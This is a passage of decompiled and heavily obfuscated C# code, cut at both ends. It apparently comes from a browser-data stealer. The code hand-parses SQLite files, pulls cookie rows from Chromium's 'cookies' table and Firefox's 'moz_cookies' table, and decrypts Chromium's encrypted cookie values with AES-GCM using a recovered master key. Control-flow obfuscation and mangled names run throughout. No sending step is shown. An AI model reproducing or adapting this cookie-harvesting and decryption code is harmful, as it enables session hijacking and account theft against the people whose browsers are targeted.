										if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_88f932ab9ad24188be3507a0e0e22289 != 0)
										{
											num6 = 3;
										}
										continue;
									case 5:
										break;
									case 6:
									{
										Array.Copy(array, 15, array4, 0, num7);
										byte[] array5 = new byte[16];
										Array.Copy(array, array.Length - 16, array5, 0, 16);
										array6 = CryptoModule.DecryptAESGCM(array4, key, array3, array5);
										if (array6 == null)
										{
											num6 = 0;
											if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_dbe92a4d709649ae94af33da55439deb == 0)
											{
												num6 = 5;
											}
											continue;
										}
										goto case 1;
									}
									case 1:
										if (array6.Length != 0)
										{
											bytes = array6.Skip(32).ToArray();
											num6 = 0;
											if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_59c817fd821543c4b6e29baf323f75cc == 0)
											{
												num6 = 0;
											}
											continue;
										}
										break;
									default:
										text = Encoding.UTF8.GetString(bytes);
										num6 = 4;
										if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_e9dfee1e65d042e48cbd938650e0e4a5 != 0)
										{
											num6 = 4;
										}
										continue;
									case 3:
										array4 = new byte[num7];
										num6 = 6;
										continue;
									case 4:
										break;
									}
									break;
								}
							}
							catch
							{
								int num8 = 0;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_a849996e41fa467d89f39224cc60ea65 == 0)
								{
									num8 = 0;
								}
								switch (num8)
								{
								default:
									try
									{
										byte[] array7 = new byte[12];
										int num9 = 7;
										while (true)
										{
											switch (num9)
											{
											case 2:
												if (array9.Length != 0)
												{
													num9 = 0;
													if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_6b3ba37cba8045438cc96cce21fb6d4b != 0)
													{
														num9 = 5;
													}
													continue;
												}
												break;
											case 1:
											{
												dQEQXVGXIfoCZXrbqPN(array, 15, array10, 0, num10);
												int num11 = 3;
												num9 = num11;
												continue;
											}
											case 8:
												break;
											case 4:
												text = Encoding.UTF8.GetString(bytes2);
												num9 = 8;
												continue;
											default:
												if (array9 != null)
												{
													num9 = 2;
													continue;
												}
												break;
											case 5:
												if (!flag2 || array9.Length <= 32)
												{
													text = (string)MpununG17X07nxiUahu(Encoding.UTF8, array9);
													break;
												}
												num9 = 6;
												continue;
											case 7:
												Array.Copy(array, 3, array7, 0, 12);
												num10 = array.Length - 3 - 12 - 16;
												array10 = new byte[num10];
												num9 = 1;
												if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_d67157295db84c6c94f75787d834ce18 != 0)
												{
													num9 = 1;
												}
												continue;
											case 6:
												bytes2 = array9.Skip(32).ToArray();
												num9 = 4;
												continue;
											case 3:
											{
												byte[] array8 = new byte[16];
												Array.Copy(array, array.Length - 16, array8, 0, 16);
												array9 = CryptoModule.DecryptAESGCM(array10, masterKey, array7, array8);
												num9 = 0;
												if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_0d5dd75b5ee44c77aca560eb33dc532d == 0)
												{
													num9 = 0;
												}
												continue;
											}
											}
											break;
										}
									}
									catch
									{
									}
									break;
								}
							}
							goto case 5;
						}
						break;
					}
					obj = "Unknown";
					goto IL_07eb;
					IL_07eb:
					text4 = (string)obj;
					obj2 = ex3NGvxHy7<string>(num3, "name");
					if (obj2 != null)
					{
						goto IL_082e;
					}
					num4 = 12;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_567162420346492c818c0ca907fb2d4b == 0)
					{
						num4 = 6;
					}
					goto IL_011a;
					IL_0835:
					byte[] array11 = Array.Empty<byte>();
					goto IL_083a;
					IL_083a:
					array = array11;
					num4 = 6;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_1047d74e9701481e8cfd57a80e444648 != 0)
					{
						num4 = 6;
					}
					goto IL_011a;
					IL_082e:
					text5 = (string)obj2;
					array11 = ex3NGvxHy7<byte[]>(num3, "encrypted_value");
					if (array11 == null)
					{
						num4 = 13;
						goto IL_011a;
					}
					goto IL_083a;
					end_IL_00df:;
				}
				catch (Exception)
				{
				}
				goto case 4;
			case 2:
				v2WogOGmBS9TiKMbqV3(100);
				if (!fPMNZRjxWM("cookies"))
				{
					return;
				}
				num3 = 0;
				num2 = 5;
				break;
			}
		}
	}

	public static List<Netsc.Cookie> ReadFirefoxCookiesTable(byte[] dbBytes)
	{
		List<Netsc.Cookie> list = new List<Netsc.Cookie>();
		tjFNJNKgoM(dbBytes);
		xVKNMtqWVY(100);
		if (!fPMNZRjxWM("moz_cookies"))
		{
			jOwNNeCaaK();
			return list;
		}
		for (int i = 0; i < HCuNqRs5g3.Count; i++)
		{
			try
			{
				string host = ex3NGvxHy7<string>(i, "host") ?? "Unknown";
				string name = ex3NGvxHy7<string>(i, "name") ?? "Unknown";
				string decryptedValue = ex3NGvxHy7<string>(i, "value") ?? "Unknown";
				string path = ex3NGvxHy7<string>(i, "path") ?? "/";
				long expiresUtc = ex3NGvxHy7<long>(i, "expiry") * 10000000;
				bool isSecure = ex3NGvxHy7<int>(i, "isSecure") == 1;
				bool isHttpOnly = ex3NGvxHy7<int>(i, "isHttpOnly") == 1;
				list.Add(new Netsc.Cookie
				{
					Host = host,
					Path = path,
					Name = name,
					DecryptedValue = decryptedValue,
					ExpiresUtc = expiresUtc,
					IsSecure = isSecure,
					IsHttpOnly = isHttpOnly
				});
			}
			catch (Exception)
			{
			}
		}
		jOwNNeCaaK();
		return list;
	}

	private static void tjFNJNKgoM(byte[] P_0)
	{
		int num = 3;
		ushort num3 = default(ushort);
		while (true)
		{
			int num2 = num;
			while (true)
			{
				switch (num2)
				{
				case 5:
					aI7NPwUrqA = (Encoding)vtdLrWGAbxoTSUeUs2V();
					return;
				case 1:
					return;
				case 6:
					num3 = Y59AH2GQ4ZAVtCFYchM(16);
					if (num3 != 1)
					{
						num2 = 0;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_bce4b204c5eb439e85306ab3613964ca == 0)
						{
							num2 = 0;
						}
						break;
					}
					goto case 4;
				case 2:
					BhuNwxfWI7 = P_0;
					num2 = 6;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_cdfe9de390644242b1462b6aba1f9268 != 0)
					{
						num2 = 6;
					}
					break;
				case 4:
					voCNelgaRH = acZNrlPACZ(20);
					switch (KWWNYnVOUI(56))
					{
					default:
						return;
					case 3:
						aI7NPwUrqA = (Encoding)EJZcgQGtnl0IZXG2o8O();
						num2 = 1;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_6b3ba37cba8045438cc96cce21fb6d4b != 0)
						{
							num2 = 1;
						}
						break;
					case 2:
						num2 = 5;
						break;
					}
					break;
				case 3:
					if (aI7NPwUrqA.GetString(P_0, 0, 16) != "SQLite format 3\0")
					{
						throw new Exception("Unsupported format");
					}
					goto end_IL_0019;
				default:
					OViNV9iDMJ = num3;
					num2 = 4;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_3917a116a02d48d1875b5fd9d8d7bb3c == 0)
					{
						num2 = 4;
					}
					break;
				}
				continue;
				end_IL_0019:
				break;
			}
			num = 2;
		}
	}

	private static void jOwNNeCaaK()
	{
		r3lZ2mGnDpJpbZtOTL7(HCuNqRs5g3);
		FwlmkjGzNZa9VJX3ZsU(sXJNoE24M5);
		int num = 0;
		if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_c32a655dd7a34285baf6ce7f51b46e3a != 0)
		{
			num = 0;
		}
		switch (num)
		{
		}
		EGANkAJsum.Clear();
	}

	private static bool fPMNZRjxWM(string P_0)
	{
		cuQowI8iVRgt22bywKo cuQowI8iVRgt22bywKo = default(cuQowI8iVRgt22bywKo);
		using (List<cuQowI8iVRgt22bywKo>.Enumerator enumerator = EGANkAJsum.GetEnumerator())
		{
			while (enumerator.MoveNext())
			{
				while (true)
				{
					IL_011b:
					cuQowI8iVRgt22bywKo current = enumerator.Current;
					int num = 1;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_58b1e0785b75430b8d08c9ece5690aa4 == 0)
					{
						num = 0;
					}
					while (true)
					{
						switch (num)
						{
						case 1:
							goto IL_009c;
						case 0:
							break;
						case 2:
							goto IL_011b;
						}
						break;
						IL_009c:
						if (WAKF7TGg6hRtxOGX71M(current.Tax8MsvS0b.ToLower(), "table") && WAKF7TGg6hRtxOGX71M(current.Sxx8KxvLXV.ToLower(), whpuQjpJeMcEOZLTcpO(P_0)))
						{
							cuQowI8iVRgt22bywKo = current;
							num = 0;
							if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_76595aacb7a74858801eb922ee96e0be == 0)
							{
								num = 0;
							}
							continue;
						}
						goto IL_010a;
					}
					break;
				}
				break;
				IL_010a:;
			}
		}
		if (cuQowI8iVRgt22bywKo.ggm8GnXkne != null)
		{
			r3lZ2mGnDpJpbZtOTL7(HCuNqRs5g3);
			int num2 = 3;
			if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_a995d4a8af804d3bb6e94cbf8f5e7cc3 == 0)
			{
				num2 = 4;
			}
			string[] collection = default(string[]);
			while (true)
			{
				switch (num2)
				{
				case 3:
					return true;
				case 2:
					break;
				default:
					sXJNoE24M5.AddRange(collection);
					num2 = 3;
					continue;
				case 4:
					sXJNoE24M5.Clear();
					num2 = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_938cb90b2e4f4c8b886168c43f551b4d == 0)
					{
						num2 = 1;
					}
					continue;
				case 1:
					collection = (string[])YclpJhpNlk2phyAZyJS(cuQowI8iVRgt22bywKo.ggm8GnXkne);
					if (!SmGHTrpZmqDY4NvwtkT((cuQowI8iVRgt22bywKo.RuE8Ld4y3C - 1) * OViNV9iDMJ))
					{
						return false;
					}
					num2 = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_3917a116a02d48d1875b5fd9d8d7bb3c != 0)
					{
						num2 = 0;
					}
					continue;
				}
				break;
			}
		}
		return false;
	}

	private static bool THdNuVfRG2(int P_0)
	{
		byte b = BhuNwxfWI7[P_0];
		if (b != 2)
		{
			int num;
			if (b == 10)
			{
				num = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_9ba120a1cd824217a1d28ab782973e99 == 0)
				{
					num = 0;
				}
			}
			else
			{
				if (b == 5)
				{
					return IqDNiT9HHS(P_0);
				}
				if (b != 13)
				{
					return false;
				}
				num = 1;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ac86196ddd5842ac8532221a90045111 == 0)
				{
					num = 1;
				}
			}
			switch (num)
			{
			case 1:
				return XXZN88H6ey(P_0);
			}
		}
		return false;
	}

	private static bool IqDNiT9HHS(int P_0)
	{
		int num = 1;
		int num2 = num;
		int num6 = default(int);
		int num8 = default(int);
		int num4 = default(int);
		int num5 = default(int);
		int num3 = default(int);
		while (true)
		{
			int num7;
			switch (num2)
			{
			case 6:
				num6 = 0;
				goto IL_0129;
			default:
				num8 = kOednIpuDeEXbYputgR(P_0 + 8);
				num2 = 8;
				break;
			case 4:
			case 5:
				num4 = QNnNfgcMiw(num5 + 2 * num6);
				num2 = 2;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_f557cbc46a0148bd9dea12ef9363f841 != 0)
				{
					num2 = 0;
				}
				break;
			case 2:
				if (P_0 >= OViNV9iDMJ)
				{
					goto case 3;
				}
				num7 = kOednIpuDeEXbYputgR(num4);
				goto IL_0195;
			case 3:
				num7 = kOednIpuDeEXbYputgR(P_0 + num4);
				goto IL_0195;
			case 7:
				return false;
			case 8:
				num5 = P_0 + 12;
				num2 = 6;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_9c609351723746c3acf0c81bb30a638d != 0)
				{
					num2 = 0;
				}
				break;
			case 1:
				{
					num3 = QNnNfgcMiw(P_0 + 3);
					num2 = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_32a0acd33c194fc19bcf3385586eaf76 == 0)
					{
						num2 = 0;
					}
					break;
				}
				IL_0195:
				if (!SmGHTrpZmqDY4NvwtkT((num7 - 1) * OViNV9iDMJ))
				{
					return false;
				}
				num6++;
				goto IL_0129;
				IL_0129:
				if (num6 >= num3)
				{
					if (THdNuVfRG2((num8 - 1) * OViNV9iDMJ))
					{
						return true;
					}
					goto case 7;
				}
				num2 = 5;
				break;
			}
		}
	}

	private static bool XXZN88H6ey(int P_0)
	{
		int num = QNnNfgcMiw(P_0 + 3);
		int num2 = P_0 + 8;
		int num3 = 6;
		List<int> list = default(List<int>);
		int num7 = default(int);
		int i = default(int);
		long num6 = default(long);
		int num13 = default(int);
		int[] array2 = default(int[]);
		List<object> list2 = default(List<object>);
		long num5 = default(long);
		List<int>.Enumerator enumerator = default(List<int>.Enumerator);
		int current = default(int);
		object item = default(object);
		int num12 = default(int);
		byte[] array = default(byte[]);
		int num11 = default(int);
		int num8 = default(int);
		int num4 = default(int);
		while (true)
		{
			switch (num3)
			{
			case 2:
				list.Add((int)Uo0NURQQys(num4, out num7));
				num3 = 4;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_1047d74e9701481e8cfd57a80e444648 != 0)
				{
					num3 = 5;
				}
				break;
			case 5:
				num4 += num7;
				goto default;
			case 8:
				i = 0;
				num3 = 16;
				break;
			case 1:
				if (P_0 >= OViNV9iDMJ)
				{
					num3 = 13;
					break;
				}
				goto IL_01f0;
			case 11:
				num6 = Uo0NURQQys(num4, out num7);
				num4 += num7;
				num3 = 14;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ab0c9c71a89142dab1bfa949567faaa4 == 0)
				{
					num3 = 14;
				}
				break;
			case 12:
			case 15:
				if (num13 < array2.Length)
				{
					num4 = array2[num13];
					num3 = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_6b3ba37cba8045438cc96cce21fb6d4b != 0)
					{
						num3 = 1;
					}
				}
				else
				{
					num3 = 3;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_c32a655dd7a34285baf6ce7f51b46e3a == 0)
					{
						num3 = 2;
					}
				}
				break;
			case 4:
				list2 = new List<object>();
				num3 = 10;
				break;
			default:
				if (num4 >= num5)
				{
					num3 = 4;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_0ecd11186c6a42fcaf4127e3397d2103 != 0)
					{
						num3 = 1;
					}
					break;
				}
				goto case 2;
			case 9:
				num13++;
				num3 = 15;
				break;
			case 6:
				array2 = new int[num];
				num3 = 8;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_b384a19ad3b8411db24468d79bd4921b != 0)
				{
					num3 = 3;
				}
				break;
			case 16:
				for (; i < num; i++)
				{
					array2[i] = QNnNfgcMiw(num2 + 2 * i);
				}
				num13 = 0;
				num3 = 12;
				break;
			case 7:
				try
				{
					while (true)
					{
						IL_05ea:
						int num9;
						if (enumerator.MoveNext())
						{
							current = enumerator.Current;
							if (current != 0)
							{
								goto IL_0477;
							}
							num9 = 21;
						}
						else
						{
							num9 = 0;
							if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_c32a655dd7a34285baf6ce7f51b46e3a != 0)
							{
								num9 = 0;
							}
						}
						goto IL_0285;
						IL_0281:
						int num10;
						num9 = num10;
						goto IL_0285;
						IL_0285:
						while (true)
						{
							switch (num9)
							{
							case 2:
								item = aI7NPwUrqA.GetString(BhuNwxfWI7, num4, num12);
								num4 += num12;
								num9 = 11;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_89c7070af56a4aa08a61eabe6a1d6035 == 0)
								{
									num9 = 11;
								}
								continue;
							case 22:
								goto IL_035b;
							case 28:
								item = YjqNB4B1YB(num4, 6);
								num4 += 6;
								num9 = 0;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ab0c9c71a89142dab1bfa949567faaa4 != 0)
								{
									num9 = 1;
								}
								continue;
							case 27:
								item = acZNrlPACZ(num4);
								num4++;
								goto case 1;
							case 6:
								goto IL_0410;
							case 24:
								item = PIJNjohd6L(num4);
								num9 = 9;
								continue;
							case 7:
								num4 += 4;
								goto case 1;
							case 8:
								goto IL_0477;
							case 1:
							case 3:
							case 11:
							case 12:
							case 17:
							case 19:
							case 23:
								list2.Add(item);
								goto IL_05ea;
							case 13:
								goto IL_052c;
							case 26:
								Array.Copy(BhuNwxfWI7, num4, array, 0, num11);
								item = array;
								num9 = 10;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ae02cb81ab734f7ca8b53c8d3c38b40a == 0)
								{
									num9 = 4;
								}
								continue;
							case 14:
								goto IL_0559;
							case 10:
								num4 += num11;
								num9 = 23;
								continue;
							case 4:
								if (current % 2 == 1)
								{
									num12 = (current - 13) / 2;
									num9 = 2;
									continue;
								}
								goto IL_05ea;
							case 9:
								num4 += 8;
								num9 = 14;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_6f70d4d093924489abcd666343430d8a == 0)
								{
									num9 = 17;
								}
								continue;
							case 5:
								item = B5hN0witdu(num4);
								num4 += 8;
								goto case 1;
							case 16:
								item = 0;
								num9 = 3;
								continue;
							case 15:
								num4 += 3;
								goto case 1;
							case 20:
								goto IL_0683;
							case 21:
								item = null;
								goto case 1;
							case 29:
								item = 1;
								num9 = 19;
								continue;
							case 25:
								num4 += 2;
								num9 = 12;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_1b16209f2f554a28b04d58d4b485e52c == 0)
								{
									num9 = 5;
								}
								continue;
							case 18:
								num11 = (current - 12) / 2;
								array = new byte[num11];
								num9 = 26;
								continue;
							case 0:
								break;
							}
							break;
							IL_0410:
							if (current % 2 == 0)
							{
								num9 = 18;
								continue;
							}
							goto IL_076c;
						}
						break;
						IL_076c:
						if (current < 13)
						{
							continue;
						}
						num10 = 4;
						goto IL_0281;
						IL_0559:
						if (current == 8)
						{
							num9 = 16;
							goto IL_0285;
						}
						goto IL_0683;
						IL_0477:
						if (current != 1)
						{
							if (current == 2)
							{
								item = xMtN3vk6gu(num4);
								num10 = 25;
								goto IL_0281;
							}
							if (current != 3)
							{
								goto IL_052c;
							}
							item = YjqNB4B1YB(num4, 3);
							num9 = 7;
							if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_9835316c23234b9f8c9ec541feb2c772 != 0)
							{
								num9 = 15;
							}
						}
						else
						{
							num9 = 1;
							if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_f0a1122ff6a749eab0be76c7836c0d59 == 0)
							{
								num9 = 27;
							}
						}
						goto IL_0285;
						IL_052c:
						if (current == 4)
						{
							item = KWWNYnVOUI(num4);
							num9 = 7;
							goto IL_0285;
						}
						goto IL_035b;
						IL_035b:
						if (current == 5)
						{
							num9 = 28;
							if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ae02cb81ab734f7ca8b53c8d3c38b40a != 0)
							{
								num9 = 28;
							}
						}
						else if (current != 6)
						{
							if (current != 7)
							{
								goto IL_0559;
							}
							num9 = 2;
							if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_6d42ef378ba34dae959fbb44b007a68f == 0)
							{
								num9 = 5;
							}
						}
						else
						{
							num9 = 24;
							if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_3917a116a02d48d1875b5fd9d8d7bb3c == 0)
							{
								num9 = 21;
							}
						}
						goto IL_0285;
						IL_0683:
						if (current != 9)
						{
							if (current < 12)
							{
								goto IL_076c;
							}
							num9 = 3;
							if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_30f578e94a0f44679ce3bd7f605d71aa == 0)
							{
								num9 = 6;
							}
						}
						else
						{
							num9 = 25;
							if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_6f70d4d093924489abcd666343430d8a == 0)
							{
								num9 = 29;
							}
						}
						goto IL_0285;
					}
				}
				finally
				{
					((IDisposable)enumerator/*cast due to .constrained prefix*/).Dispose();
				}
				HCuNqRs5g3.Add(new uv8kWi8pjLFVSPuuTd4(num8, list2.ToArray()));
				num3 = 9;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_e75fdea7fc304fd4bdae69333a2e493a == 0)
				{
					num3 = 3;
				}
				break;
			case 3:
				return true;
			case 14:
				num5 = num4 + num6 - num7;
				num3 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_89c7070af56a4aa08a61eabe6a1d6035 != 0)
				{
					num3 = 0;
				}
				break;
			case 13:
				num4 += P_0;
				goto IL_01f0;
			case 10:
				{
					enumerator = list.GetEnumerator();
					num3 = 7;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_90878a188ca14028a4eb8ad5b1631513 == 0)
					{
						num3 = 2;
					}
					break;
				}
				IL_01f0:
				Uo0NURQQys(num4, out num7);
				num4 += num7;
				num8 = (int)Uo0NURQQys(num4, out num7);
				num4 += num7;
				list = new List<int>();
				num3 = 11;
				break;
			}
		}
	}

	private static bool xVKNMtqWVY(int P_0)
	{
		int num = 2;
		int num2 = num;
		byte b = default(byte);
		while (true)
		{
			switch (num2)
			{
			case 2:
				b = BhuNwxfWI7[P_0];
				num2 = 1;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_4e5b2f2d2a2647f08b802ae3025c54f8 != 0)
				{
					num2 = 0;
				}
				break;
			default:
				switch (b)
				{
				case 10:
					break;
				case 13:
					return pjXZBJpiknHKCiWBYiq(P_0);
				default:
					return false;
				case 5:
					return a57NKEsF6G(P_0);
				}
				goto IL_0057;
			case 1:
				{
					if (b != 2)
					{
						num2 = 0;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_2b2368c4632a4edc8d5c60a220a7e38a == 0)
						{
							num2 = 0;
						}
						break;
					}
					goto IL_0057;
				}
				IL_0057:
				return false;
			}
		}
	}

	private static bool a57NKEsF6G(int P_0)
	{
		int num = Y59AH2GQ4ZAVtCFYchM(P_0 + 3);
		int num2 = KWWNYnVOUI(P_0 + 8);
		int num3 = 4;
		int num7 = default(int);
		int num5 = default(int);
		int num6 = default(int);
		while (true)
		{
			int num4;
			switch (num3)
			{
			default:
				if (num7 < num)
				{
					num3 = 3;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ccacbe0f81a74df5bf33a4f0778d6d7b != 0)
					{
						num3 = 2;
					}
					continue;
				}
				goto case 2;
			case 5:
				if (P_0 >= OViNV9iDMJ)
				{
					num4 = kOednIpuDeEXbYputgR(P_0 + num5);
					break;
				}
				num3 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_9c609351723746c3acf0c81bb30a638d == 0)
				{
					num3 = 1;
				}
				continue;
			case 2:
				if (!v2WogOGmBS9TiKMbqV3((num2 - 1) * OViNV9iDMJ))
				{
					return false;
				}
				return true;
			case 4:
				num6 = P_0 + 12;
				num7 = 0;
				num3 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_0bc8b267bfa54292a9e9e8a4dbf325d8 == 0)
				{
					num3 = 0;
				}
				continue;
			case 3:
				num5 = Y59AH2GQ4ZAVtCFYchM(num6 + 2 * num7);
				num3 = 3;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_4899d714891f4bd0a51b7c59d6921660 == 0)
				{
					num3 = 5;
				}
				continue;
			case 1:
				num4 = KWWNYnVOUI(num5);
				break;
			}
			if (v2WogOGmBS9TiKMbqV3((num4 - 1) * OViNV9iDMJ))
			{
				num7++;
				num3 = 6;
				continue;
			}
			break;
		}
		return false;
	}

	private static bool ethNS2tbbU(int P_0)
	{
		int num = 2;
		long num11 = default(long);
		int num4 = default(int);
		int num5 = default(int);
		List<int>.Enumerator enumerator = default(List<int>.Enumerator);
		byte[] array2 = default(byte[]);
		int num15 = default(int);
		object item = default(object);
		int num16 = default(int);
		List<object> list = default(List<object>);
		int num7 = default(int);
		string text3 = default(string);
		int num8 = default(int);
		int[] array = default(int[]);
		int num6 = default(int);
		int num9 = default(int);
		int num12 = default(int);
		string text = default(string);
		string text2 = default(string);
		int num13 = default(int);
		string text4 = default(string);
		List<int> list2 = default(List<int>);
		long num10 = default(long);
		while (true)
		{
			int num2 = num;
			while (true)
			{
				int num3;
				switch (num2)
				{
				case 16:
					num11 = Uo0NURQQys(num4, out num5);
					num4 += num5;
					num2 = 17;
					continue;
				case 4:
					try
					{
						while (enumerator.MoveNext())
						{
							while (true)
							{
								IL_048c:
								int current = enumerator.Current;
								int num14;
								if (current == 0)
								{
									num14 = 16;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_9835316c23234b9f8c9ec541feb2c772 == 0)
									{
										num14 = 10;
									}
									goto IL_00ce;
								}
								goto IL_0500;
								IL_00ce:
								while (true)
								{
									switch (num14)
									{
									case 25:
										break;
									case 24:
										goto IL_015e;
									case 13:
										goto IL_0175;
									case 18:
